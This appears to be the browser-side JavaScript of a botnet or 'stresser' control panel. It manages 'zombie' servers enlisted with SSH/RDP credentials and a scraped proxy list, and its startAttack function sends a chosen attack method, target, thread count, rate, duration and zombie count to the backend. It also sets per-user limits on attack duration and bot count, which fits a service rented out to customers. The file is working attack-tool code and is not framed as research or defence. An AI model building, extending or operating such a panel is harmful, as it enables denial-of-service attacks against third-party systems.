let currentUser = null;

function openModal(id) {
  document.getElementById(id).classList.remove('hidden');
  document.getElementById(id).classList.add('flex');
}

function closeModal(id) {
  document.getElementById(id).classList.add('hidden');
  document.getElementById(id).classList.remove('flex');
}

function setServerType(type) {
  document.getElementById('srv-type').value = type;
  const btnSsh = document.getElementById('btn-type-ssh');
  const btnRdp = document.getElementById('btn-type-rdp');
  
  if (type === 'ssh') {
    btnSsh.className = 'py-2 rounded-lg bg-indigo-600 text-white text-sm font-medium transition';
    btnRdp.className = 'py-2 rounded-lg bg-white/10 text-slate-400 text-sm font-medium hover:bg-white/20 transition';
    document.getElementById('srv-user').value = 'root';
  } else {
    btnRdp.className = 'py-2 rounded-lg bg-indigo-600 text-white text-sm font-medium transition';
    btnSsh.className = 'py-2 rounded-lg bg-white/10 text-slate-400 text-sm font-medium hover:bg-white/20 transition';
    document.getElementById('srv-user').value = 'Administrator';
  }
}

function showSSHGuide() {
  alert("To enable SSH on Windows (for automation), run this in PowerShell as Administrator:\n\nAdd-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0\nStart-Service sshd\nSet-Service -Name sshd -StartupType 'Automatic'\nNew-NetFirewallRule -Name 'OpenSSH-Server-In-TCP' -DisplayName 'OpenSSH Server (sshd)' -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22");
}

async function login() {
  const u = document.getElementById('login-user').value;
  const p = document.getElementById('login-pass').value;
  const err = document.getElementById('login-err');
  err.classList.add('hidden');
  try {
    const res = await fetch('/api/login', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({username: u, password: p}) });
    const data = await res.json();
    if (res.ok) { currentUser = data.user; initApp(); }
    else { err.innerText = data.error; err.classList.remove('hidden'); }
  } catch (e) { err.innerText = 'Connection error'; err.classList.remove('hidden'); }
}

async function logout() { await fetch('/api/logout'); window.location.reload(); }

function toggleSidebar() {
  document.getElementById('sidebar').classList.toggle('-translate-x-full');
  document.getElementById('sidebar-overlay').classList.toggle('hidden');
}

function nav(page, el) {
  document.querySelectorAll('.content').forEach(c => c.classList.add('hidden'));
  document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
  document.getElementById('page-' + page).classList.remove('hidden');
  if(el) el.classList.add('active');
  if (window.innerWidth < 768) toggleSidebar();
  if(page === 'servers') loadServers();
  if(page === 'users') loadUsers();
  if(page === 'proxies') loadProxies();
}

async function initApp() {
  document.getElementById('login-screen').classList.add('hidden');
  document.getElementById('app').classList.remove('hidden'); document.getElementById('app').classList.add('flex');
  document.getElementById('top-username').innerText = currentUser.username;
  document.getElementById('top-role').innerText = currentUser.role;
  if (currentUser.role === 'owner' || currentUser.role === 'admin') document.querySelectorAll('.admin-only').forEach(e => e.classList.remove('hidden'));
  document.getElementById('lim-dur').innerText = currentUser.maxDuration === 0 ? 'Unlimited' : currentUser.maxDuration + 's';
  document.getElementById('lim-zombie').innerText = currentUser.maxZombies === 0 ? 'Unlimited' : currentUser.maxZombies;
  loadDashboard();
}

async function loadDashboard() {
  const res = await fetch('/api/stats'); const data = await res.json();
  document.getElementById('s-total').innerText = data.totalZombies;
  document.getElementById('s-online').innerText = data.onlineZombies;
  document.getElementById('s-busy').innerText = data.busyZombies;
  document.getElementById('s-free').innerText = data.freeZombies;
  document.getElementById('zombie-avail').innerText = data.freeZombies + ' free';
  document.getElementById('s-proxies').innerText = data.totalProxies;
  document.getElementById('proxy-updated').innerText = data.lastProxyUpdate ? new Date(data.lastProxyUpdate).toLocaleString() : 'Never';
}

async function startAttack(btn) {
  const resDiv = document.getElementById('atk-result');
  const payload = {
    method: document.getElementById('atk-method').value,
    target: document.getElementById('atk-target').value,
    threads: document.getElementById('atk-threads').value,
    rate: document.getElementById('atk-rate').value,
    duration: document.getElementById('atk-duration').value,
    zombieCount: document.getElementById('atk-zombies').value
  };
  btn.innerText = 'Launching...'; btn.disabled = true;
  resDiv.innerHTML = '<span class="text-indigo-400">Dispatching packets...</span>';
  const res = await fetch('/api/attack', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(payload) });
  const data = await res.json();
  if (res.ok) {
    let html = '<span class="text-emerald-400">' + data.message + '</span>';
    if (data.details.failed.length > 0) html += '<br><span class="text-red-400 text-xs">Failed: ' + data.details.failed.join(', ') + '</span>';
    resDiv.innerHTML = html; 
    loadDashboard();
  } else resDiv.innerHTML = '<span class="text-red-400">' + data.error + '</span>';
  btn.innerText = 'Launch Attack'; btn.disabled = false;
}

async function loadServers() {
  const res = await fetch('/api/servers'); const data = await res.json();
  document.getElementById('servers-table').innerHTML = data.map(s => {
    let statusHtml = '';
    if (s.status === 'offline') {
      statusHtml = '<span class="text-red-400 font-bold">Offline</span>';
    } else if (s.status === 'attacking') {
      statusHtml = '<span class="text-amber-400 font-bold flex items-center gap-1"><svg class="animate-spin h-3 w-3" viewBox="0 0 24 24" fill="none" stroke="currentColor"><circle cx="12" cy="12" r="10" stroke-width="4" opacity="0.3"/><path d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4z" fill="currentColor"/></svg> Attacking</span>';
    } else {
      statusHtml = '<span class="text-emerald-400 font-bold">Online</span>';
    }

    return `<tr class="border-b border-white/5">
      <td class="px-4 py-3 text-sm">${s.name}</td>
      <td class="px-4 py-3 text-sm"><code>${s.host}</code></td>
      <td class="px-4 py-3"><span class="text-xs font-bold uppercase ${s.type === 'rdp' ? 'text-purple-400' : 'text-blue-400'}">${s.type}</span></td>
      <td class="px-4 py-3">${statusHtml}</td>
      <td class="px-4 py-3"><button onclick="delServer('${s.id}')" class="bg-red-600 text-white px-3 py-1 rounded-lg text-xs">Delete</button></td>
    </tr>`;
  }).join('');
}

async function deployServer() {
  const payload = {
    name: document.getElementById('srv-name').value,
    host: document.getElementById('srv-host').value,
    port: document.getElementById('port-field').value,
    username: document.getElementById('srv-user').value,
    password: document.getElementById('srv-pass').value,
    type: document.getElementById('srv-type').value
  };
  
  if (!payload.host || !payload.username || !payload.password) return alert('Please fill all fields');
  
  closeModal('modal-server');
  openModal('modal-setup');
  const logDiv = document.getElementById('setup-log');
  const closeBtn = document.getElementById('btn-setup-close');
  
  logDiv.innerHTML = `> Establishing connection to ${payload.host}...\n`;
  closeBtn.classList.add('hidden');
  
  try {
    const response = await fetch('/api/servers/deploy', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify(payload)
    });
    
    const reader = response.body.getReader();
    const decoder = new TextDecoder();
    
    while (true) {
      const { value, done } = await reader.read();
      if (done) break;
      const chunk = decoder.decode(value, { stream: true });
      logDiv.innerHTML += chunk;
      logDiv.scrollTop = logDiv.scrollHeight;
    }
    
    closeBtn.classList.remove('hidden');
    loadServers();
    loadDashboard();
    
    document.getElementById('srv-name').value = '';
    document.getElementById('srv-host').value = '';
    document.getElementById('srv-pass').value = '';
    
  } catch (e) {
    logDiv.innerHTML += `\n> ❌ CONNECTION LOST: ${e.message}`;
    closeBtn.classList.remove('hidden');
  }
}

async function delServer(id) { if(!confirm('Delete?')) return; await fetch('/api/servers/' + id, { method: 'DELETE' }); loadServers(); }

async function loadUsers() {
  const res = await fetch('/api/users'); const data = await res.json();
  document.getElementById('users-table').innerHTML = data.map(u => `
    <tr class="border-b border-white/5">
      <td class="px-4 py-3 text-sm">${u.username}</td>
      <td class="px-4 py-3 capitalize text-sm">${u.role}</td>
      <td class="px-4 py-3 text-sm">${u.maxDuration === 0 ? '∞' : u.maxDuration + 's'}</td>
      <td class="px-4 py-3 text-sm">${u.maxZombies === 0 ? '∞' : u.maxZombies}</td>
      <td class="px-4 py-3">${u.username !== 'root' ? `<button onclick="delUser('${u.username}')" class="bg-red-600 text-white px-3 py-1 rounded-lg text-xs">Delete</button>` : '<span class="text-slate-500 text-xs">Protected</span>'}</td>
    </tr>
  `).join('');
}

async function addUser() {
  const payload = {
    username: document.getElementById('usr-name').value,
    password: document.getElementById('usr-pass').value,
    role: document.getElementById('usr-role').value,
    maxDuration: document.getElementById('usr-maxdur').value,
    maxZombies: document.getElementById('usr-maxzombie').value
  };

  if (!payload.username || !payload.password) return alert('Please fill all fields');

  try {
    const res = await fetch('/api/users', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(payload) });
    const data = await res.json();
    if(res.ok) { 
      closeModal('modal-user'); 
      loadUsers(); 
      document.getElementById('usr-name').value = '';
      document.getElementById('usr-pass').value = '';
    } else {
      alert('Error: ' + data.error);
    }
  } catch(e) { alert('Server error'); }
}

async function delUser(username) { if(!confirm('Delete user?')) return; await fetch('/api/users/' + username, { method: 'DELETE' }); loadUsers(); }

async function loadProxies() {
  const res = await fetch('/api/proxies'); const data = await res.json();
  document.getElementById('proxy-count').innerText = data.count;
  document.getElementById('proxy-last-update').innerText = data.lastUpdated ? new Date(data.lastUpdated).toLocaleString() : 'Never';
  document.getElementById('proxy-table').innerHTML = data.list.map(p => `
    <tr class="border-b border-white/5">
      <td class="px-4 py-3 font-mono text-sm">${p}</td>
      <td class="px-4 py-3"><button onclick="delProxy('${encodeURIComponent(p)}')" class="bg-red-600 text-white px-3 py-1 rounded-lg text-xs">Remove</button></td>
    </tr>
  `).join('') || '<tr><td colspan="2" class="text-center py-4 text-slate-500">No proxies</td></tr>';
}

async function scrapeProxies(btn) {
  btn.innerText = 'Scraping...'; btn.disabled = true;
  const res = await fetch('/api/proxies/scrape', { method: 'POST' });
  const data = await res.json();
  if (data.success) { alert('Scraped ' + data.count + ' proxies!'); loadProxies(); }
  else alert('Failed: ' + data.error);
  btn.innerText = 'Scrape Live'; btn.disabled = false;
}

async function uploadProxies(input) {
  if (!input.files[0]) return;
  const formData = new FormData(); formData.append('file', input.files[0]);
  const res = await fetch('/api/proxies/upload', { method: 'POST', body: formData });
  const data = await res.json();
  if (data.success) { alert('Added ' + data.count + ' proxies!'); loadProxies(); }
  else alert('Failed: ' + data.error);
  input.value = '';
}

async function addProxy() {
  const proxy = document.getElementById('proxy-input').value.trim();
  if(!proxy) return;
  const res = await fetch('/api/proxies/add', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({proxy}) });
  const data = await res.json();
  if(res.ok) { closeModal('modal-proxy'); document.getElementById('proxy-input').value = ''; loadProxies(); }
  else alert(data.error);
}

async function delProxy(proxy) {
  if(!confirm('Remove?')) return;
  await fetch('/api/proxies/' + proxy, { method: 'DELETE' });
  loadProxies();
}

document.addEventListener('DOMContentLoaded', () => {
  fetch('/api/me').then(r => { if(r.ok) r.json().then(u => { currentUser = u; initApp(); }); });
  setInterval(() => { 
    if (document.getElementById('app') && !document.getElementById('app').classList.contains('hidden')) {
      loadDashboard();
      if (!document.getElementById('page-servers').classList.contains('hidden')) {
        loadServers();
      }
    }
  }, 5000);
});